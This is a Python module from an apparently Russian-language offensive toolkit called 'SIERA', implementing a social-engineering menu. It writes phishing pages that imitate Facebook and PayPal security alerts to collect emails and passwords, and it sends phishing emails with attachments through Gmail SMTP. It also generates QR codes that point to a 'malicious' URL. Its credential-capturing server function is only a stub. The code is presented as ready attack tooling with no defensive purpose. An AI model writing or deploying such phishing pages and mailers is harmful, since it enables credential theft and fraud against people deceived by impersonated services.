# modules/social_engineering.py
import os
import smtplib
import threading
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from email.mime.base import MIMEBase
from email import encoders
from http.server import HTTPServer, BaseHTTPRequestHandler
from colorama import Fore, Style

try:
    import qrcode
except ImportError:
    qrcode = None  # Set to None if not available

class SocialEngineering:
    def __init__(self):
        self.phishing_data = []
        
    def create_phishing_page(self, service):
        """Создание фишинговой страницы"""
        templates = {
            'facebook': '''
            <html>
            <body>
                <h2>Facebook Security Alert</h2>
                <p>Your account has unusual activity. Please verify your identity.</p>
                <form method="POST">
                    <input type="text" name="email" placeholder="Email or Phone">
                    <input type="password" name="password" placeholder="Password">
                    <input type="submit" value="Secure Account">
                </form>
            </body>
            </html>
            ''',
            'paypal': '''
            <html>
            <body>
                <h2>PayPal Security Check</h2>
                <p>We detected suspicious login attempt. Verify your account.</p>
                <form method="POST">
                    <input type="email" name="email" placeholder="Email">
                    <input type="password" name="password" placeholder="Password">
                    <input type="submit" value="Verify Account">
                </form>
            </body>
            </html>
            '''
        }
        return templates.get(service, "<h1>Login Page</h1><form method='POST'><input name='username'><input name='password' type='password'><input type='submit'></form>")
    
    def send_phishing_email(self, target_email, sender_email, sender_password, subject, message, attachment=None):
        """Отправка фишингового email"""
        try:
            msg = MIMEMultipart()
            msg['From'] = sender_email
            msg['To'] = target_email
            msg['Subject'] = subject
            
            msg.attach(MIMEText(message, 'html'))
            
            if attachment:
                with open(attachment, "rb") as f:
                    part = MIMEBase('application', 'octet-stream')
                    part.set_payload(f.read())
                encoders.encode_base64(part)
                part.add_header('Content-Disposition', f"attachment; filename= {os.path.basename(attachment)}")
                msg.attach(part)
            
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(sender_email, sender_password)
            server.send_message(msg)
            server.quit()
            
            print(f"{Fore.GREEN}[+] Email отправлен на {target_email}{Style.RESET_ALL}")
        except Exception as e:
            print(f"{Fore.RED}[-] Ошибка отправки: {e}{Style.RESET_ALL}")
    
    def generate_malicious_qr(self, url, filename):
        """Генерация QR-кода с вредоносной ссылкой"""
        if qrcode is None:
            print(f"{Fore.RED}[-] Модуль qrcode недоступен{Style.RESET_ALL}")
            input("Нажмите Enter...")
            return
            
        qr = qrcode.QRCode(version=1, box_size=10, border=5)
        qr.add_data(url)
        qr.make(fit=True)
        
        img = qr.make_image(fill_color="black", back_color="white")
        img.save(filename)
        print(f"{Fore.GREEN}[+] QR-код сохранен как {filename}{Style.RESET_ALL}")
    
    def start_phishing_server(self, port):
        """Запуск фишингового сервера"""
        print(f"{Fore.RED}[-] Функция фишингового сервера временно недоступна{Style.RESET_ALL}")
        # NOTE: Full implementation would require a custom HTTP server to capture credentials
        # This is a placeholder to avoid errors
        input("Нажмите Enter...")

    def social_menu(self):
        """Меню социальной инженерии"""
        while True:
            print(f'''
{Fore.MAGENTA}СОЦИАЛЬНАЯ ИНЖЕНЕРИЯ SIERA{Style.RESET_ALL}

{Fore.GREEN}[01]{Style.RESET_ALL} Создать фишинговую страницу
{Fore.GREEN}[02]{Style.RESET_ALL} Отправить фишинговый email
{Fore.GREEN}[03]{Style.RESET_ALL} Генерация вредоносного QR
{Fore.GREEN}[04]{Style.RESET_ALL} Запуск фишингового сервера

{Fore.RED}[00]{Style.RESET_ALL} Назад
            ''')
            
            choice = input(f"{Fore.CYAN}Выберите метод:{Style.RESET_ALL} ")
            
            if choice == '01':
                service = input("Сервис (facebook/paypal): ")
                page = self.create_phishing_page(service)
                with open(f"phishing_{service}.html", "w") as f:
                    f.write(page)
                print(f"{Fore.GREEN}[+] Фишинговая страница создана: phishing_{service}.html{Style.RESET_ALL}")
                input("Нажмите Enter...")
                
            elif choice == '02':
                target = input("Целевой email: ")
                sender = input("Отправитель email: ")
                password = input("Пароль отправителя: ")
                subject = input("Тема письма: ")
                message = input("Текст письма: ")
                self.send_phishing_email(target, sender, password, subject, message)
                input("Нажмите Enter...")
                
            elif choice == '03':
                url = input("Целевой URL: ")
                filename = input("Имя файла QR-кода: ")
                self.generate_malicious_qr(url, filename)
                input("Нажмите Enter...")
                
            elif choice == '04':
                port = int(input("Порт для сервера: "))
                self.start_phishing_server(port)
                input("Нажмите Enter...")
                
            elif choice == '00':
                break
            else:
                print(f"{Fore.RED}Неверный выбор!{Style.RESET_ALL}")
